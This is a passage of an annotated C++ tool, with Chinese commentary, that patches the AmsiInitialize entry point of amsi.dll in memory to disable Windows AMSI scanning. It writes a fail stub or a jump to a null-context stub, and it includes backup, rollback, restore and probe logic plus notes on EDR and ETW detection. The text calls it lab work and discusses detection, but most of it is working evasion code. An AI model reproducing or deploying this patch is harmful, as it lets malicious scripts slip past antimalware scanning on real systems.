    std::wstring wp = toWide(path.c_str());
    if (wp.empty()) { err = ERROR_INVALID_PARAMETER; why = "backup path is not valid ANSI text"; return false; }
    HANDLE h = CreateFileW(wp.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { err = GetLastError(); why = "create backup failed: " + winErr(err); return false; }
    // 一次写入全部文本并关闭句柄；写失败保留错误码，写成功但长度不符归 ERROR_WRITE_FAULT
    DWORD written = 0;
    BOOL ok = WriteFile(h, text.data(), static_cast<DWORD>(text.size()), &written, nullptr);
    DWORD werr = ok ? 0 : GetLastError();
    CloseHandle(h);
    if (!ok || written != text.size()) { err = werr ? werr : ERROR_WRITE_FAULT; why = "write backup failed: " + winErr(err); return false; }
    return true;
}
// readBackupFile：读取备份文件至多 4096 字节到 text；失败在 err 写错误码（不存在时为 ERROR_FILE_NOT_FOUND）。
bool readBackupFile(const std::wstring& path, std::string& text, DWORD& err) {
    std::vector<uint8_t> bytes;
    bool tooBig = false;
    if (!readFileCapped(path, 4096, bytes, err, tooBig)) {
        if (tooBig) err = ERROR_FILE_TOO_LARGE;
        return false;
    }
    text.assign(bytes.begin(), bytes.end());
    return true;
}
```
条件：见卡头前提；本段只读磁盘 `System32\amsi.dll`（由调用方传入路径）与备份文件，不写系统目录、不修改磁盘 DLL；PE 解析仅支持 PE32+，输出仅用于恢复入口原字节。
检测/噪声：无独立行为，随主流程（备份写入与 `--restore`）触发；读取 `amsi.dll` 文件与创建本地备份文件会留下文件访问痕迹，备份文件位于当前工作目录的测试路径，用后删除。

### 9. 页保护基线、字节写入、回滚守卫

本段封装入口内存操作：`PatchGuard` 记录入口地址、基线保护、原 16 字节与自写桩地址；`queryBaseline` 用 `VirtualQuery` 校验入口为已提交的 `MEM_IMAGE` 区域且范围足够；`readEntryBytes` 读取内存；`writeEntryBytes` 完成 `VirtualProtect(RWX)` → 逐字节写 → `MemoryBarrier` → `FlushInstructionCache` → 回读比对 → 恢复基线保护，任何步骤失败都尽量恢复保护并返回错误码；`freeStub` 释放桩页；`rollbackGuard` 恢复原字节、释放桩并清除 `armed`。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 9/14 段：页保护基线、字节写入、回滚守卫
// PatchGuard：记录一次补丁操作的可回滚状态；armed 为 true 表示入口已改动，dst 原字节用于回滚，
// stub 为方案 B 分配的桩页（进程清理时释放）；guard 析构时若仍 armed 会尝试静默回滚。
struct PatchGuard {
    PVOID addr = nullptr;
    DWORD baseline = 0;
    std::vector<uint8_t> orig;
    PVOID stub = nullptr;
    bool armed = false;
    ~PatchGuard();
};
// queryBaseline：核对入口地址与 16 字节长度落在同一个已提交 MEM_IMAGE 区域，且保护不含 NOACCESS/GUARD；
// 成功写 baseline 保护值返回 true，失败写 why 供上层归 E_VERIFY。
bool queryBaseline(PVOID addr, DWORD len, DWORD& baseline, std::string& why) {
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(addr, &mbi, sizeof(mbi)) == 0) { why = "VirtualQuery(entry) failed: " + winErr(GetLastError()); return false; }
    if (mbi.State != MEM_COMMIT) { why = "entry page is not committed"; return false; }
    if (mbi.Type != MEM_IMAGE) { why = "entry page is not MEM_IMAGE"; return false; }
    // 拒绝 PAGE_NOACCESS、PAGE_GUARD 与执行保护之外的不可访问组合
    DWORD prot = mbi.Protect & 0xFF;
    if (prot == PAGE_NOACCESS || (mbi.Protect & PAGE_GUARD) != 0) { why = "entry page is not accessible"; return false; }
    // 计算偏移并把 16 字节与区域末尾比较，防止跨页或越界覆盖相邻区域
    size_t delta = static_cast<size_t>(reinterpret_cast<uint8_t*>(addr) - static_cast<uint8_t*>(mbi.BaseAddress));
    if (delta >= mbi.RegionSize || mbi.RegionSize - delta < len) { why = "entry range crosses region boundary"; return false; }
    baseline = mbi.Protect;
    return true;
}
// readEntryBytes：从入口地址复制 len 字节到新向量；调用前已由 queryBaseline 确认可读范围。
std::vector<uint8_t> readEntryBytes(PVOID addr, DWORD len) {
    std::vector<uint8_t> out(len);
    std::memcpy(out.data(), addr, len);
    return out;
}
// writeEntryBytes：临时改入口页为 PAGE_EXECUTE_READWRITE，逐字节写入并刷新指令缓存，回读校验后恢复基线保护。
// 成功返回 true；失败返回 false 并在 err 写 Win32 错误码、why 写原因；恢复保护失败优先报告其错误码。
bool writeEntryBytes(PVOID addr, const std::vector<uint8_t>& data, DWORD baseline, DWORD& err, std::string& why) {
    err = 0;
    DWORD old = 0;
    // 只改覆盖长度所在页的保护；同时记录原保护用于诊断
    if (!VirtualProtect(addr, data.size(), PAGE_EXECUTE_READWRITE, &old)) {
        err = GetLastError();
        why = "VirtualProtect RWX failed: " + winErr(err);
        return false;
    }
    // volatile 写入并加内存屏障，确保指令缓存刷新前写入已完成
    volatile uint8_t* p = static_cast<volatile uint8_t*>(addr);
    for (size_t i = 0; i < data.size(); ++i) p[i] = data[i];
    MemoryBarrier();
    // 刷新当前进程指令缓存，使其它核与并发调用观察到新指令
    BOOL flushed = FlushInstructionCache(GetCurrentProcess(), addr, data.size());
    DWORD flushErr = flushed ? 0 : GetLastError();
    // 回读比对，记录不一致但不提前返回，保证一定先恢复页保护
    bool match = true;
    for (size_t i = 0; i < data.size(); ++i) {
        if (p[i] != data[i]) { match = false; break; }
    }
    // 无论回读与刷新结果如何，都先恢复基线保护；恢复失败会阻塞后续判断
    DWORD tmp = 0;
    if (!VirtualProtect(addr, data.size(), baseline, &tmp)) {
        err = GetLastError();
        why = "VirtualProtect restore failed: " + winErr(err);
        return false;
    }
    if (!flushed) { err = flushErr; why = "FlushInstructionCache failed: " + winErr(err); return false; }
    if (!match) { err = ERROR_BAD_FORMAT; why = "readback verification mismatch"; return false; }
    return true;
}
// freeStub：释放方案 B 分配的自写桩页；空指针安全，释放失败不改变后续流程。
void freeStub(PVOID stub) {
    if (stub) VirtualFree(stub, 0, MEM_RELEASE);
}
// rollbackGuard：若 guard.armed，把入口写回 guard.orig 并恢复基线保护，释放桩页并清除 armed；
// 返回是否恢复成功；失败在 err/why 写原因，由调用方决定记日志与退出码。
bool rollbackGuard(PatchGuard& guard, DWORD& err, std::string& why) {
    if (!guard.armed) return true;
    // 先恢复 16 字节原内容，确保入口不再指向桩或失败桩
    bool ok = writeEntryBytes(guard.addr, guard.orig, guard.baseline, err, why);
    // 无论字节恢复是否成功都释放桩并解除 armed，避免析构再次尝试
    freeStub(guard.stub);
    guard.stub = nullptr;
    guard.armed = false;
    return ok;
}
// PatchGuard 析构：兜底回滚仍在生效的补丁；不抛异常、不写日志，失败由进程退出或外部恢复兜底。
PatchGuard::~PatchGuard() {
    if (!armed) return;
    DWORD err = 0; std::string why;
    rollbackGuard(*this, err, why);
}
```
条件：见卡头前提；本段只在已确认位于 `amsi.dll` 映像的入口地址上操作；写保护与写字节要求入口页可临时改为可写，EDR/CFG/CIG/ACG 限制下 `VirtualProtect` 可能返回拒绝访问。
检测/噪声：`VirtualProtect` 改 `MEM_IMAGE` 页保护与后续字节写入是核心可观测点（ETW-TI `NtProtectVirtualMemory`/EDR 内存写监控、入口字节与磁盘映像差异）；`MEM_IMAGE` 页短暂 RWX 后回到基线保护，轮询页保护难以稳定捕获该窗口；同进程操作不产生 Sysmon 10。

### 10. 模块路径校验与导出解析

本段负责确认目标模块与本卡要调用的导出：`queryModulePath` 取已加载 `amsi.dll` 的完整路径，`moduleIsSystem32Amsi` 与 `GetSystemDirectoryW` 拼出的 `<SystemDir>\amsi.dll` 做忽略大小写比较，拒绝其它路径的 `amsi.dll`；`resolveExport` 用 `GetProcAddress` 取导出地址并用 `VirtualQuery` 确认位于该模块的 `MEM_IMAGE` 映像内；`AmsiExports` 汇总探针所需函数指针。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 10/14 段：模块路径校验与导出解析
// queryModulePath：取得模块完整路径（宽字符）；缓冲区不足或失败时返回空串，由调用方按路径校验失败处理。
std::wstring queryModulePath(HMODULE h) {
    wchar_t buf[1024] = {};
    DWORD n = GetModuleFileNameW(h, buf, 1024);
    if (n == 0 || n >= 1024) return {};
    return std::wstring(buf, n);
}
// moduleIsSystem32Amsi：确认已加载模块路径严格等于 <SystemDir>\amsi.dll（CompareStringOrdinal 忽略大小写）；
// 不匹配时写 why 并返回 false，用于阻断非 System32 路径的 DLL 搜索顺序风险。
bool moduleIsSystem32Amsi(HMODULE h, std::wstring& fullPath, std::string& why) {
    fullPath = queryModulePath(h);
    if (fullPath.empty()) { why = "GetModuleFileNameW(amsi.dll) failed"; return false; }
    // 取系统目录并拼出期望路径；系统目录查询失败按校验失败处理
    wchar_t sys[MAX_PATH] = {};
    UINT n = GetSystemDirectoryW(sys, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) { why = "GetSystemDirectoryW failed"; return false; }
    std::wstring expected = std::wstring(sys, n) + L"\\amsi.dll";
    if (CompareStringOrdinal(fullPath.c_str(), -1, expected.c_str(), -1, TRUE) != CSTR_EQUAL) {
        why = "loaded amsi.dll path is not System32\\amsi.dll";
        return false;
    }
    return true;
}
// resolveExport：按导出名取函数地址并确认该地址属于 amsi.dll 的已提交 MEM_IMAGE 区域；
// 失败写 why 返回 false（导出缺失或地址不在模块映像内），调用方归 E_INTERNAL 或 E_VERIFY。
bool resolveExport(HMODULE h, const char* name, BYTE*& addr, std::string& why) {
    FARPROC p = GetProcAddress(h, name);
    if (!p) { why = std::string("GetProcAddress failed for ") + name; return false; }
    // 校验导出地址落在 amsi.dll 映像中，防止转发/钩子把写入引向别处
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(reinterpret_cast<LPCVOID>(p), &mbi, sizeof(mbi)) == 0) {
        why = "VirtualQuery(export) failed"; return false;
    }
    if (mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE || mbi.AllocationBase != h) {
        why = std::string(name) + " is not inside amsi.dll image";
        return false;
    }
    addr = reinterpret_cast<BYTE*>(p);
    return true;
}
// AmsiExports：探针需要的三个函数指针集合；init 由入口地址直接转换，openSession/scanBuffer 由导出解析取得。
struct AmsiExports {
    PFN_AmsiInitialize init = nullptr;
    PFN_AmsiOpenSession openSession = nullptr;
    PFN_AmsiScanBuffer scanBuffer = nullptr;
};
```
条件：见卡头前提；本段只在当前进程已加载的 `amsi.dll` 上操作，不加载其它模块、不跨进程查询；`--load` 时模块仍须位于 System32，否则被拒绝。
检测/噪声：解析阶段本身只读内存与导出表，不产生独立遥测；程序随后 `VirtualProtect`/写入口时才会触发页保护与代码页改写观测；`--load` 触发的 `LoadLibraryW` 可能产生 Sysmon 7（`ImageLoad`）中 `ImageLoaded=\System32\amsi.dll` 的记录。

### 11. 自写桩分配、补丁应用与入口恢复

本段实现两种方案的写入动作：`allocateStub` 分配一页可写内存写入 15 字节桩，刷新指令缓存并降为 `PAGE_EXECUTE_READ`，失败即释放；`applyPatch` 在 `fail` 模式调用 `writeEntryBytes` 写 6 字节失败桩，在 `null-context` 模式先分配桩再把 12 字节绝对跳转写到入口。`PatchGuard` 的原字节与基线保护由调用方预先保存，写入失败或异常由上层回滚。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 11/14 段：自写桩分配、补丁应用与入口恢复
// allocateStub：分配一页可写内存写入桩代码，刷新指令缓存后改为 PAGE_EXECUTE_READ；
// 成功返回页地址；失败写 err/why 并释放已分配页，不留下可写可执行页。
PVOID allocateStub(const std::vector<uint8_t>& code, DWORD& err, std::string& why) {
    err = 0;
    if (code.empty() || code.size() > kMaxStubLen) { err = ERROR_INVALID_PARAMETER; why = "stub code size invalid"; return nullptr; }
    // 以 RW 初始保护分配私有页，写入固件字节后再降为 RX
    PVOID page = VirtualAlloc(nullptr, kStubPageSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!page) { err = GetLastError(); why = "VirtualAlloc(stub) failed: " + winErr(err); return nullptr; }
    std::memcpy(page, code.data(), code.size());
    MemoryBarrier();
    // 先刷新一次指令缓存，再改 RX 并再次刷新，保证跳到桩时看到完整指令
    if (!FlushInstructionCache(GetCurrentProcess(), page, code.size())) {
        err = GetLastError(); VirtualFree(page, 0, MEM_RELEASE);
        why = "FlushInstructionCache(stub) failed: " + winErr(err); return nullptr;
    }
    DWORD old = 0;
    if (!VirtualProtect(page, kStubPageSize, PAGE_EXECUTE_READ, &old)) {
        err = GetLastError(); VirtualFree(page, 0, MEM_RELEASE);
        why = "VirtualProtect(stub RX) failed: " + winErr(err); return nullptr;
    }
    FlushInstructionCache(GetCurrentProcess(), page, code.size());
    return page;
}
// applyPatch：按方案把入口改为 6 字节 fail 桩或 12 字节跳转到自写桩；guard 已保存原字节与基线保护。
// 成功时 guard.armed=true 并返回 true；失败写 err/why 返回 false，guard.armed 可能在写入中途为 true 由上层回滚。
bool applyPatch(BYTE* entry, DWORD baseline, const std::string& mode, PatchGuard& guard, DWORD& err, std::string& why) {
    err = 0;
    if (mode == "fail") {
        // 方案 A：改写入口 6 字节为 mov eax,0x80000005; ret
        std::vector<uint8_t> patch = buildFailPatch();
        emitLog("INFO", 1, "patch.protect", 0, "VirtualProtect entry for fail patch len=" + std::to_string(patch.size()));
        guard.armed = true;  // 先置位：若写入/回读失败，上层 catch 按原字节回滚
        if (!writeEntryBytes(entry, patch, baseline, err, why)) return false;
        emitLog("INFO", 1, "patch.applied", 0, "AmsiInitialize entry overwritten with fail stub: " + hexEncode(patch), nullptr, kFailLen);
        return true;
    }
    // 方案 B：先分配可执行桩，再写 12 字节跳转；写入口失败时保留 guard.stub 供上层回滚释放
    std::vector<uint8_t> stubCode = buildNullCtxStub();
    PVOID stub = allocateStub(stubCode, err, why);
    if (!stub) return false;
    std::vector<uint8_t> jump = buildJumpPatch(reinterpret_cast<uint64_t>(stub));
    emitLog("INFO", 1, "stub.allocated", 0, "null-context stub allocated RX: " + formatPtr(stub), nullptr, static_cast<long long>(stubCode.size()));
    guard.stub = stub;
    guard.armed = true;
    if (!writeEntryBytes(entry, jump, baseline, err, why)) return false;
    emitLog("INFO", 1, "patch.applied", 0, "AmsiInitialize entry overwritten with jump to stub: " + hexEncode(jump), nullptr, kJumpLen);
    return true;
}
```
条件：见卡头前提；仅在已确认位于 System32 `amsi.dll` 映像且基线合法的入口上写入；`amsi.dll` 被第三方安全产品保护或 CFG/CIG/ACG 限制时 `VirtualProtect`/执行桩可能失败（本卡未实测具体返回码）。
检测/噪声：`stub.allocated` 对应一次私有 `PAGE_EXECUTE_READ` 页分配（内存扫描可按可执行私有页与桩字节特征发现）；`patch.applied` 对应 `amsi.dll` `.text` 入口被改写为失败桩或跳转，页保护在短时间内变为 RWX 后恢复基线；入口改写与页保护翻转是内存扫描、YARA 与 ETW-TI/EDR 的主要观测点。

### 12. SEH 保护的 AMSI 调用链探针

本段用 MSVC SEH 把探针调用包在 `__try/__except` 内，在方案 A 下确认 `AmsiInitialize` 返回失败且上下文保持 `NULL`，在方案 B 下确认返回 `S_OK` 但上下文为空，并按宿主可能的错误行为继续以空上下文调用 `AmsiOpenSession` 与 `AmsiScanBuffer`。任何调用触发访问冲突时由 `logAccessViolation` 记录 `probe.access_violation` 并置 `needRollback`，由 `run` 回滚入口；测试内容仅为自备无害字符串 `cskf-lab-probe-content`。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 12/14 段：SEH 保护的 AMSI 调用链探针
// HrCall：一次探针调用的结果；hr 为 HRESULT（异常时保留 0xFFFFFFFF），av 为异常码（0 表示无异常）。
struct HrCall { uint32_t hr; LONG av; };
// callInit：在 SEH 保护下调用 AmsiInitialize；捕获访问冲突等 SEH 异常记录 GetExceptionCode()，
// 避免裸调用导致进程崩溃；函数内无 C++ 对象，不触发编译器对象展开限制。
HrCall callInit(PFN_AmsiInitialize fn, LPCWSTR appName, PVOID* ctx) {
    HrCall r{0xFFFFFFFFu, 0};
    __try { r.hr = static_cast<uint32_t>(fn(appName, ctx)); }
    __except (EXCEPTION_EXECUTE_HANDLER) { r.av = GetExceptionCode(); }
    return r;
}
// callOpenSession：在 SEH 保护下调用 AmsiOpenSession(ctx, &session)，用于观察空上下文的下游行为。
HrCall callOpenSession(PFN_AmsiOpenSession fn, PVOID ctx, PVOID* session) {
    HrCall r{0xFFFFFFFFu, 0};
    __try { r.hr = static_cast<uint32_t>(fn(ctx, session)); }
    __except (EXCEPTION_EXECUTE_HANDLER) { r.av = GetExceptionCode(); }
    return r;
}
// callScanBuffer：在 SEH 保护下调用 AmsiScanBuffer(ctx, buffer, len, name, session, &result)，
// 使用调用方提供的自备无害缓冲；异常时同样只记录异常码返回。
HrCall callScanBuffer(PFN_AmsiScanBuffer fn, PVOID ctx, PVOID buf, ULONG len, LPCWSTR name, PVOID session, INT* result) {
    HrCall r{0xFFFFFFFFu, 0};
    __try { r.hr = static_cast<uint32_t>(fn(ctx, buf, len, name, session, result)); }
    __except (EXCEPTION_EXECUTE_HANDLER) { r.av = GetExceptionCode(); }
    return r;
}
// logAccessViolation：统一记录探针访问冲突事件（rc=3，短码 E_VERIFY），置 needRollback 并返回 false。
bool logAccessViolation(const char* stage, LONG av, bool& needRollback, std::string& why) {
    std::string detail = "E_VERIFY: access violation in " + std::string(stage);
    emitLog("ERROR", 3, "probe.access_violation", 3,
            std::string(stage) + " raised exception " + formatHex32(static_cast<uint32_t>(av)), detail.c_str());
    needRollback = true;
    why = std::string("access violation in ") + stage;
    return false;
}
// runProbe：按方案验证补丁效果并模拟调用方下游行为。
// 方案 A：初始化须失败且 ctx 保持 NULL；未给 --force-call-chain 时记录短路，给出时继续以 NULL 上下文调用 OpenSession。
// 方案 B：初始化须 S_OK 且 ctx 为 NULL；随后用 NULL 上下文调用 OpenSession 与（若成功）ScanBuffer。
// 任一调用抛 SEH 异常时置 needRollback=true 并返回 false；返回值只反映探针是否符合预期。
bool runProbe(const Options& opt, const AmsiExports& ex, const std::wstring& appName, bool& needRollback, std::string& why) {
    needRollback = false;
    if (!ex.init || !ex.openSession || !ex.scanBuffer) { why = "probe exports missing"; needRollback = true; return false; }
    PVOID ctx = nullptr;  // 调用方惯例：初始化前先把上下文置 NULL，方案 A 不写入则保持 NULL
    HrCall ci = callInit(ex.init, appName.c_str(), &ctx);
    if (ci.av != 0) return logAccessViolation("AmsiInitialize", ci.av, needRollback, why);
    emitLog("INFO", 1, "probe.init", 0, "AmsiInitialize returned " + formatHr(ci.hr) + (ctx ? " context=non-null" : " context=NULL"));
    if (opt.patchMode == "fail") {
        // 方案 A 期望：返回失败 HRESULT 且不改写调用方预置的 NULL 上下文
        if (ci.hr == kHrOk || !hrFailed(ci.hr) || ctx != nullptr) {
            emitLog("ERROR", 3, "fatal", 3, "fail patch did not produce failed init with NULL context", "E_VERIFY: unexpected init result");
            needRollback = true; why = "fail patch unexpected init result"; return false;
        }
        if (!opt.forceCallChain) {
            emitLog("INFO", 1, "probe.short_circuit", 0, "caller observes failed init and stops AMSI chain");
            return true;
        }
        // 仅模拟忽略失败的宿主：继续以 NULL 上下文调用 OpenSession，观察失败 HRESULT 或访问冲突
        PVOID session = nullptr;
        HrCall co = callOpenSession(ex.openSession, ctx, &session);
        if (co.av != 0) return logAccessViolation("AmsiOpenSession(NULL)", co.av, needRollback, why);
        emitLog("INFO", 1, "probe.chain_failed", 0, "AmsiOpenSession(NULL) returned " + formatHr(co.hr));
        return true;
    }
    // 方案 B 期望：返回 S_OK 但 ctx 仍为 NULL，迫使只看 HRESULT 的调用方进入空上下文下游
    if (ci.hr != kHrOk || ctx != nullptr) {
        emitLog("ERROR", 3, "fatal", 3, "null-context patch did not return S_OK with NULL context", "E_VERIFY: unexpected init result");
        needRollback = true; why = "null-context patch unexpected init result"; return false;
    }
    emitLog("INFO", 1, "probe.result", 0, "init returned S_OK with NULL context; downstream calls simulated");
    PVOID session = nullptr;
    HrCall co = callOpenSession(ex.openSession, ctx, &session);
    if (co.av != 0) return logAccessViolation("AmsiOpenSession(NULL)", co.av, needRollback, why);
    emitLog("INFO", 1, "probe.chain_failed", 0, "AmsiOpenSession(NULL) returned " + formatHr(co.hr));
    // 若下游第一步返回 S_OK（例如实现容忍空上下文），再试 ScanBuffer 以覆盖整链失效观测
    if (co.hr == kHrOk) {
        char probeBuf[] = "cskf-lab-probe-content";
        INT scanResult = 0;
        HrCall cs = callScanBuffer(ex.scanBuffer, ctx, probeBuf, static_cast<ULONG>(sizeof(probeBuf) - 1), L"cskf-lab-probe", session, &scanResult);
        if (cs.av != 0) return logAccessViolation("AmsiScanBuffer(NULL)", cs.av, needRollback, why);
        emitLog("INFO", 1, "probe.chain_failed", 0, "AmsiScanBuffer(NULL) returned " + formatHr(cs.hr));
    }
    return true;
}
```
条件：见卡头前提；探针仅调用当前进程内 `amsi.dll` 导出，测试缓冲为固定无害字符串；`/EHa` 使 SEH 异常可被 `__try/__except` 捕获，不同 Windows 版本对空上下文的处理可能是返回 HRESULT 失败或访问冲突，两者都按失败分支记录，不能假定固定返回码。
检测/噪声：`probe.init` 与后续 `AmsiOpenSession`/`AmsiScanBuffer` 调用本身通常不产生独立 Sysmon 事件，但在 PowerShell 等宿主中对应 AMSI 状态 ETW（`Amsi_Init` 的 `init-True`/`init-False`/`ScanContent-InitFail`/`AmsiScanBuffer-<hr>`）；若空上下文触发访问冲突且未被宿主捕获，可能产生应用崩溃/Windows 错误报告与应用日志事件；本程序用 SEH 捕获并回滚，自产 `probe.access_violation` 仅作本机记录。

### 13. 只读自检与入口恢复

本段实现 `--selftest` 与 `--restore`：`runSelftest` 只输出当前方案将写入的字节/长度与占位信息，不加载模块、不分配内存；`resolveRestoreOrig` 优先读备份文件，缺失时从磁盘 System32 `amsi.dll` 导出表重算 16 字节原字节；`runRestore` 比较当前入口，已是原字节则跳过，是已知补丁形态才写回，遇到未知字节拒绝覆盖（避免覆盖其它产品的钩子）。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 13/14 段：只读自检与入口恢复
// runSelftest：不加载模块、不写内存，按当前方案输出桩/跳转模板与长度到 stdout，并记录 selftest 日志。
int runSelftest(const Options& opt) {
    emitLog("INFO", 1, "selftest.begin", 0, "selftest: parsing config and printing target bytes only");
    if (opt.patchMode == "fail") {
        // 方案 A：输出 6 字节桩与返回 HRESULT，不调用 VirtualProtect 或 LoadLibraryW
        std::vector<uint8_t> p = buildFailPatch();
        std::printf("selftest ok: mode=fail app_name=%s patch_len=%u patch_hex=%s hr=%s no_memory_write=1\n",
                    opt.appName.c_str(), static_cast<unsigned>(patchLenForMode(opt.patchMode)), hexEncode(p).c_str(),
                    formatHr(kFailHr).c_str());
    } else {
        // 方案 B：输出 15 字节桩与 12 字节跳转模板；跳转目标运行时才由 VirtualAlloc 决定
        std::vector<uint8_t> stub = buildNullCtxStub();
        std::vector<uint8_t> jump = buildJumpPatch(0x1122334455667788ull);
        std::printf("selftest ok: mode=null-context app_name=%s stub_len=%u stub_hex=%s jump_len=%u jump_template_hex=%s no_memory_write=1\n",
                    opt.appName.c_str(), static_cast<unsigned>(stub.size()), hexEncode(stub).c_str(),
                    static_cast<unsigned>(patchLenForMode(opt.patchMode)), hexEncode(jump).c_str());
    }
    emitLog("INFO", 1, "selftest.ok", 0, "selftest passed without touching amsi.dll");
    return 0;
}
// resolveRestoreOrig：为 `--restore` 取得入口原 16 字节：优先读备份文件；缺失时从磁盘 System32 amsi.dll 导出表重算；
// 备份存在但格式非法、读取被拒或磁盘解析失败时按 D02 退出码抛出。
std::vector<uint8_t> resolveRestoreOrig(const Options& opt, const std::wstring& modulePath) {
    std::vector<uint8_t> orig;
    std::wstring backupW = toWide(opt.backupFile.c_str());
    if (backupW.empty()) throw PatchError(1, "E_ARG", "backup path is not valid ANSI text");
    // 备份存在：解析 orig_hex 行；格式不符直接拒绝，不尝试猜测原字节
    std::string text; DWORD berr = 0;
    if (readBackupFile(backupW, text, berr)) {
        if (!parseBackupText(text, orig)) throw PatchError(3, "E_VERIFY", "backup format invalid: expect orig_hex=<16 bytes>");
        emitLog("INFO", 1, "backup.read", 0, "original entry bytes read from backup", nullptr, kOrigLen);
        return orig;
    }
    // 备份不存在时回退到磁盘 PE 导出；其它读取错误（权限/IO）不静默忽略
    if (berr != ERROR_FILE_NOT_FOUND && berr != ERROR_PATH_NOT_FOUND) {
        if (berr == ERROR_ACCESS_DENIED) throw PatchError(4, "E_PERM", "backup read access denied");
        throw PatchError(3, "E_VERIFY", "backup read failed: " + winErr(berr));
    }
    DWORD derr = 0; std::string why;
    if (!readDiskExportEntry(modulePath, "AmsiInitialize", kOrigLen, orig, derr, why)) {
        emitLog("WARN", 1, "disk.orig", 0, "cannot derive original bytes from disk amsi.dll: " + oneLine(why, 160));
        if (derr == ERROR_ACCESS_DENIED) throw PatchError(4, "E_PERM", "disk amsi.dll access denied");
        throw PatchError(3, "E_VERIFY", "disk export parse failed: " + why);
    }
    emitLog("INFO", 1, "disk.orig", 0, "original entry bytes derived from System32 amsi.dll export", nullptr, kOrigLen);
    return orig;
}
// runRestore：把入口恢复为原 16 字节；当前入口已是原字节时记 restore.not_needed 不写内存；
// 当前入口不是本卡已知补丁形态时拒绝写回（避免覆盖其它产品钩子），按 E_VERIFY 退出。
int runRestore(const Options& opt, const std::wstring& modulePath, PatchGuard& guard) {
    // 先解析恢复源，再比较当前入口；比较使用 kOrigLen 字节统一大小
    std::vector<uint8_t> orig = resolveRestoreOrig(opt, modulePath);
    std::vector<uint8_t> current = readEntryBytes(guard.addr, kOrigLen);
    if (current == orig) {
        emitLog("INFO", 1, "restore.not_needed", 0, "entry already matches original bytes; no memory write");
        return 0;
    }
    // 只恢复 fail 桩或 48 B8 .. FF E0 跳转形态；未知字节可能属于其它产品，拒绝覆盖
    if (!isKnownPatch(current)) {
        emitLog("ERROR", 3, "restore.unknown_bytes", 3,
                "entry bytes are neither original nor a known patch; refusing to overwrite", "E_VERIFY: unknown entry bytes");
        return 3;
    }
    DWORD werr = 0; std::string why;
    if (!writeEntryBytes(guard.addr, orig, guard.baseline, werr, why)) {
        int rc = (werr == ERROR_ACCESS_DENIED) ? 4 : 2;
        throw PatchError(rc, rc == 4 ? "E_PERM" : "E_INTERNAL", why);
    }
    emitLog("INFO", 1, "restore.applied", 0, "entry restored from original bytes", nullptr, kOrigLen);
    return 0;
}
```
条件：见卡头前提；`--selftest` 不调用 `LoadLibraryW`/`VirtualAlloc`/`VirtualProtect`、不写内存；`--restore` 需要 `amsi.dll` 仍在当前进程加载且路径为 System32，初始覆盖保护须可写，备份缺失时需要读取磁盘 System32 `amsi.dll`。
检测/噪声：`--selftest` 无系统改动；`--restore` 与正常补丁一样触发一次入口页保护改写与字节写回，恢复后入口与磁盘一致；读取磁盘 `amsi.dll` 与备份文件留下文件访问痕迹，备份文件用后删除。

### 14. `run` 主流程、异常回滚与 `main`

本段把各环节串成完整流程：参数与配置 → `--help` → `--selftest` → x64 检查 → 模块定位（未加载默认跳过或 `--load`）→ System32 校验 → 导出解析 → 基线与原字节读取 → `--restore` 或幂等检查 → 写备份 → 补丁写入与回读 → 探针与回滚 → 成功日志。`PatchError` 与标准异常分别映射到 D02 退出码，`catch` 在需要时回滚入口并记 `patch.rollback` 与 `fatal`。

```cpp
// AmsiInitialize返回失败补丁.cpp 第 14/14 段：run 主流程、异常回滚与 main 入口
// run：解析参数与配置，按顺序执行自检、模块定位、System32 校验、基线读取、恢复或补丁写入与探针；
// 任何 PatchError/std 异常在 catch 中按 guard 状态回滚入口并输出 fatal 日志，返回 D02 退出码。
int run(int argc, char** argv) {
    Options opt;
    PatchGuard guard;
    try {
        // 1) 参数与四层配置；--help 在读取配置前直接打印用法并退出 0
        parseArgs(argc, argv, opt);
        if (opt.help) { printUsage(); return 0; }
        resolveOptions(opt);
        emitLog("INFO", 1, "config.loaded", 0,
                "config loaded: log_level=" + opt.logLevel + " patch_mode=" + opt.patchMode +
                " app_name=" + opt.appName + " selftest=" + (opt.selftest ? "1" : "0") +
                " restore=" + (opt.restore ? "1" : "0") + " load=" + (opt.loadAmsi ? "1" : "0") +
                " probe=" + (opt.probe ? "1" : "0"));
        // 2) 只读自检：不加载模块、不改内存
        if (opt.selftest) return runSelftest(opt);
#if !defined(_M_X64)
        throw PatchError(3, "E_VERIFY", "only x64 build is supported");
#endif
        // 3) 模块定位：未加载时默认跳过并记录；仅 --load 才在自有隔离进程内加载
        HMODULE hmod = GetModuleHandleW(L"amsi.dll");
        if (!hmod) {
            if (!opt.loadAmsi) {
                emitLog("WARN", 1, "module.not_loaded", 0, "amsi.dll not loaded in current process; patch skipped");
                emitLog("INFO", 1, "run.ok", 0, "skipped: module absent, no memory modified");
                return 0;
            }
            emitLog("INFO", 1, "module.load", 0, "loading amsi.dll into current process (lab only)");
            hmod = LoadLibraryW(L"amsi.dll");
            if (!hmod) throw PatchError(1, "E_NOT_FOUND", "LoadLibraryW(amsi.dll) failed: " + winErr(GetLastError()));
        }
        // 4) System32 路径校验与导出解析
        std::wstring fullPath; std::string why;
        if (!moduleIsSystem32Amsi(hmod, fullPath, why)) {
            emitLog("ERROR", 3, "module.reject", 3, why, "E_VERIFY: module path rejected");
            throw PatchError(3, "E_VERIFY", why);
        }
        emitLog("INFO", 1, "module.loaded", 0, "amsi.dll located in System32: base=" + formatPtr(hmod));
        BYTE* initAddr = nullptr;
        if (!resolveExport(hmod, "AmsiInitialize", initAddr, why))
            throw PatchError(2, "E_INTERNAL", why);
        emitLog("INFO", 1, "export.resolved", 0, "AmsiInitialize resolved: addr=" + formatPtr(initAddr));
        // 5) 入口区域检查与 16 字节原内容读取
        DWORD baseline = 0;
        if (!queryBaseline(initAddr, kOrigLen, baseline, why))
            throw PatchError(3, "E_VERIFY", why);
